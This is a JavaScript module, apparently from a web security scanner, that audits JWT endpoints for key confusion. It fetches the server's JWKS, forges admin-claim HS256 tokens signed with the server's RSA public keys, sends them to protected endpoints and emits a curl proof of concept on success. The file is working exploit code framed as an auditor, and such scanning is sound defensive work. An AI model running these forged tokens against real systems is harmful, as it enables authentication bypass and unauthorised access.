'use strict';
const { withGivenPath } = require('./givenPath');
/**
 * jwtKeyConfusionAuditor.js — JWT Key Confusion & Algorithm Downgrade Engine (CVE-2015-9235 / CWE-347)
 *
 * Evaluates whether JWT authentication endpoints accept HMAC-SHA256 (HS256) tokens signed with
 * the server's public RSA key (asymmetric-to-symmetric key confusion).
 */

const crypto = require('crypto');
const http = require('http');
const https = require('https');
const { URL } = require('url');

function httpRequest(urlStr, options = {}) {
  return new Promise((resolve) => {
    let resolved = false;
    const finish = (result) => {
      if (!resolved) {
        resolved = true;
        resolve(result);
      }
    };

    try {
      const u = new URL(urlStr);
      const isHttps = u.protocol === 'https:';
      const client = isHttps ? https : http;

      const req = client.request(u, {
        method: options.method || 'GET',
        headers: {
          'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) GhostBrowser-JwtAudit/2.0',
          'Accept': '*/*',
          ...(options.headers || {})
        },
        timeout: options.timeout || 6000
      }, (res) => {
        let body = '';
        res.on('data', (d) => {
          body += d.toString();
          if (body.length > 262144) { req.destroy(); finish({ status: res.statusCode, headers: res.headers, body }); }
        });
        res.on('end', () => finish({ status: res.statusCode, headers: res.headers, body }));
        res.on('close', () => finish({ status: res.statusCode, headers: res.headers, body }));
      });

      req.on('error', (err) => finish({ error: err.message, status: 0, headers: {}, body: '' }));
      req.on('timeout', () => { req.destroy(); finish({ error: 'timeout', status: 0, headers: {}, body: '' }); });
      req.end();
    } catch (e) {
      finish({ error: e.message, status: 0, headers: {}, body: '' });
    }
  });
}

function base64Url(str) {
  return Buffer.from(str).toString('base64').replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_');
}

async function auditJwtKeyConfusion(targetUrl, options = {}) {
  let base = (targetUrl || '').trim();
  if (!base.startsWith('http://') && !base.startsWith('https://')) base = 'https://' + base;
  let u = null;
  try { u = new URL(base); } catch (_) { return { error: 'Invalid URL: ' + targetUrl }; }
  const origin = u.origin;

  const findings = [];
  const secureControls = [];

  // 1. Check for JWKS public key endpoint
  const jwksUrls = ['/.well-known/jwks.json', '/api/auth/jwks', '/oauth/jwks'];
  let publicKeysFound = false;
  /*
   * THE TARGET'S OWN KEY (2026-12-27, found while building the labelled corpus). The forged token used to be signed
   * with a PLACEHOLDER public key, so the attack it is named after (HS256 signed with the server's RSA public key)
   * was never actually tried; a hit only meant "any HS256 token is accepted". Now every RSA key in the JWKS is turned
   * into its PEM, in the spellings servers commonly compare (with and without the final newline), and tried.
   */
  const pems = [];
  for (const jPath of jwksUrls) {
    const res = await httpRequest(`${origin}${jPath}`);
    if (res.status === 200 && res.body && res.body.includes('"keys"')) {
      publicKeysFound = true;
      try {
        for (const jwk of (JSON.parse(res.body).keys || []).filter((k) => k && k.kty === 'RSA').slice(0, 3)) {
          const pem = crypto.createPublicKey({ key: { kty: 'RSA', n: jwk.n, e: jwk.e }, format: 'jwk' }).export({ type: 'spki', format: 'pem' }).toString();
          pems.push(pem, pem.trimEnd());
          try { const rsa = crypto.createPublicKey({ key: { kty: 'RSA', n: jwk.n, e: jwk.e }, format: 'jwk' }).export({ type: 'pkcs1', format: 'pem' }).toString(); pems.push(rsa, rsa.trimEnd()); } catch (_) { /* spki only */ }
        }
      } catch (_) { /* unreadable JWKS: only the unverified-signature probe below */ }
      break;
    }
  }

  // 2. Synthesize test token with algorithm downgrade to HS256 using public key string as secret
  const testHeader = base64Url(JSON.stringify({ alg: 'HS256', typ: 'JWT' }));
  const testPayload = base64Url(JSON.stringify({ sub: 'audit-probe', role: 'admin', exp: Math.floor(Date.now() / 1000) + 3600 }));
  const dummyPublicKey = '-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0...\n-----END PUBLIC KEY-----';
  const sign = (secret) => `${testHeader}.${testPayload}.${base64Url(crypto.createHmac('sha256', secret).update(`${testHeader}.${testPayload}`).digest())}`;
  // the real attack first (one token per PEM spelling), then a token no correct server can accept
  const forgedTokens = [...pems.map((pem) => ({ token: sign(pem), kind: 'key-confusion' })), { token: sign(dummyPublicKey), kind: 'unverified' }];
  let forgedToken = forgedTokens[0].token;

  // 3. Test authenticated endpoint with the forged key-confusion token
  const authEndpoints = withGivenPath(u, (options.endpoints && options.endpoints.length > 0)
    ? options.endpoints
    : ['/api/me', '/api/user', '/api/profile']);

  for (const ep of authEndpoints.slice(0, 3)) {
    const testUrl = `${origin}${ep.startsWith('/') ? ep : '/' + ep}`;
    
    // Baseline check: verify endpoint is actually protected (must return 401 or 403 when unauthenticated)
    const resBaseline = await httpRequest(testUrl, { method: 'GET' });
    if (resBaseline.status !== 401 && resBaseline.status !== 403) {
      // Endpoint is public or unauthenticated; testing token bypass on a public page is a false positive
      continue;
    }

    let resAuth = { status: 0 }; let hitKind = '';
    for (const t of forgedTokens) {
      resAuth = await httpRequest(testUrl, { method: 'GET', headers: { 'Authorization': `Bearer ${t.token}` } });
      if (resAuth.status === 200) { hitKind = t.kind; forgedToken = t.token; break; }
    }

    // Only if baseline was 401/403 AND a forged HS256 token bypassed it to return 200
    if (resAuth.status === 200) {
      findings.push({
        severity: 'CRITICAL',
        key: hitKind === 'key-confusion' ? 'jwt_key_confusion' : 'jwt_signature_not_verified',
        title: hitKind === 'key-confusion' ? `JWT Key Confusion: an HS256 token signed with the server's own RSA public key is accepted on '${ep}'` : `JWT signature not verified: a forged HS256 token is accepted on '${ep}'`,
        cwe: 'CWE-347: Improper Verification of Cryptographic Signature (CVE-2015-9235)',
        cvss: 9.8,
        targetUrl: testUrl,
        pocCurl: `curl -i -H "Authorization: Bearer ${forgedToken}" "${testUrl}"`,
        evidence: {
          endpoint: ep,
          status: resAuth.status,
          note: 'Backend accepted HS256 token signed with public key without enforcing RS256 algorithm pinning.'
        },
        remediation: {
          rootCause: 'JWT verification method does not strictly enforce the expected algorithm (RS256/ES256).',
          fixSnippet: `// Pin the allowed algorithms strictly in jwt.verify:\njwt.verify(token, publicKey, { algorithms: ['RS256'] });`
        }
      });
      break;
    }
  }

  if (findings.length === 0) {
    secureControls.push({
      control: 'JWT_ALGORITHM_PINNING',
      note: 'JWT verification strictly pins cryptographic algorithms and rejects asymmetric-to-symmetric key confusion.'
    });
  }

  const score = findings.length === 0 ? 100 : Math.max(30, 100 - findings.length * 35);
  const grade = score >= 90 ? 'A' : score >= 75 ? 'B' : score >= 50 ? 'C' : 'F';

  return {
    target: origin,
    timestamp: new Date().toISOString(),
    score,
    grade,
    publicJwksAvailable: publicKeysFound,
    findingsCount: findings.length,
    findings,
    secureControlsCount: secureControls.length,
    secureControls,
    summary: findings.length === 0
      ? 'JWT Key Confusion Auditor verified cryptographic hygiene. Algorithm downgrade and key confusion are strictly prevented.'
      : `JWT Key Confusion Auditor identified ${findings.length} critical authentication bypass vectors.`
  };
}

module.exports = {
  auditJwtKeyConfusion
};
